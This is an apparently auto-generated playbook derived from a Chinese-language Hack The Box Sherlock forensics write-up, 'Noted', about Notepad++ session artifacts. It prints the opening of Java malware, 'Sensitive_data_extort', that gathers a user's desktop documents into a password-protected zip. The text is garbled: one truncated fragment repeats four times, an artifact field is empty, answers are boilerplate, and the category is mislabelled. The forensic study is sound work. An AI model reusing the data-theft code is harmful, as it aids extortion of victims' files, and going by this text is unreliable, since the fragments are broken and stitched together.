# Noted

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A57CCA8B7510B862`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Sherlocks/Noted/index.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Sherlocks/Noted/index.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

西蒙用于 AWS 操作的脚本的完整路径是什么？ 首先先将样本进行解压，压缩包内的目录为 得到以下文件 在 config.xml 中得到以下记录 C:\Users\Simon.stark\Documents\Dev_Ops\AWS_objects migration.pl import java.io.FileInputStream; import java.io.FileOutputStream; import java.io.IOException; import java.util.ArrayList; import java.util.Arrays; import java.util.List; import java.util.zip.ZipEntry; import java.util.zip.ZipOutputStream; public class Sensitive_data_extort { public static void main(String[] args) { String username = System.getProperty("user.name"); String desktopDirectory = "C:\\Users\\" + username + "\\Desktop\\"; List extensions = Arrays.asList("zip", "docx", "ppt", "xls", "md", "txt", "pdf"); List collectedFiles = new ArrayList<>(); collectFiles(new File(desktopDirectory), extensions, collectedFiles); String zipFilePath = desktopDirectory + "Forela-Dev-Data.zip"; String password = <REDACTED_SECRET>"; createZipArchive(collectedF

## Concept

西蒙用于 AWS 操作的脚本的完整路径是什么？ 首先先将样本进行解压，压缩包内的目录为 得到以下文件 在 config.xml 中得到以下记录 C:\Users\Simon.stark\Documents\Dev_Ops\AWS_objects migration.pl import java.io.FileInputStream; import java.io.FileOutputStream; import java.io.IOException; import java.util.ArrayList; import java.util.Arrays; import java.util.List; import java.util.zip.ZipEntry; import java.util.zip.ZipOutputStream; public class Sensitive_data_extort { public static void main(String[] args) { String username = System.getProperty("user.name"); String desktopDirectory = "C:\\Users\\" + username + "\\Desktop\\"; List extensions = Arrays.asList("zip", "docx", "ppt", "xls", "md", "txt", "pdf"); List collectedFiles = new ArrayList<>(); collectFiles(new File(desktopDirectory), extensions, collectedFiles); String zipFilePath = desktopDirectory + "Forela-Dev-Data.zip"; String password = <REDACTED_SECRET>"; createZipArchive(collectedF

## Objective

Reproduce the documented solution for Noted and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 1
- Task 1 (command 2)
- Task 1 (command 3)

## Tools

python, file, sherlock

## Phases

### analysis: Task 1

西蒙用于 AWS 操作的脚本的完整路径是什么？ 首先先将样本进行解压，压缩包内的目录为 得到以下文件 在 config.xml 中得到以下记录 C:\Users\Simon.stark\Documents\Dev_Ops\AWS_objects migration.pl import java.io.FileInputStream; import java.io.FileOutputStream; import java.io.IOException; import java.util.ArrayList; import java.util.Arrays; import java.util.List; import java.util.zip.ZipEntry; import java.util.zip.ZipOutputStream; public class Sensitive_data_extort { public static void main(String[] args) { String username = System.getProperty("user.name"

Documented artifact:
\Noted\C\Users\Simon.stark\AppData\Roaming\Notepad++

**Expected:** 根据 `Notepad++` 社区提供给的信息 [Need Explanation of a few Session.xml Parameters & Values | Notepad++ Community](https://community.notepad-plus-plus.org/topic/22662/need-explanation-of-a-few-session-xml-parameters-values)

使用脚本进行计算

### analysis: Task 1 (command 2)

西蒙用于 AWS 操作的脚本的完整路径是什么？ 首先先将样本进行解压，压缩包内的目录为 得到以下文件 在 config.xml 中得到以下记录 C:\Users\Simon.stark\Documents\Dev_Ops\AWS_objects migration.pl import java.io.FileInputStream; import java.io.FileOutputStream; import java.io.IOException; import java.util.ArrayList; import java.util.Arrays; import java.util.List; import java.util.zip.ZipEntry; import java.util.zip.ZipOutputStream; public class Sensitive_data_extort { public static void main(String[] args) { String username = System.getProperty("user.name"

Documented artifact:
D:.
│  config.xml
│  session.xml
│
└─backup
        LootAndPurge.java@2023-07-24_145332
        YOU HAVE BEEN HACKED.txt@2023-07-24_150548

**Expected:** 根据 `Notepad++` 社区提供给的信息 [Need Explanation of a few Session.xml Parameters & Values | Notepad++ Community](https://community.notepad-plus-plus.org/topic/22662/need-explanation-of-a-few-session-xml-parameters-values)

使用脚本进行计算

### analysis: Task 1 (command 3)

西蒙用于 AWS 操作的脚本的完整路径是什么？ 首先先将样本进行解压，压缩包内的目录为 得到以下文件 在 config.xml 中得到以下记录 C:\Users\Simon.stark\Documents\Dev_Ops\AWS_objects migration.pl import java.io.FileInputStream; import java.io.FileOutputStream; import java.io.IOException; import java.util.ArrayList; import java.util.Arrays; import java.util.List; import java.util.zip.ZipEntry; import java.util.zip.ZipOutputStream; public class Sensitive_data_extort { public static void main(String[] args) { String username = System.getProperty("user.name"

Documented artifact:

**Expected:** 根据 `Notepad++` 社区提供给的信息 [Need Explanation of a few Session.xml Parameters & Values | Notepad++ Community](https://community.notepad-plus-plus.org/topic/22662/need-explanation-of-a-few-session-xml-parameters-values)

使用脚本进行计算

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Sherlocks/Noted/index.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Sherlocks/Noted/index.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
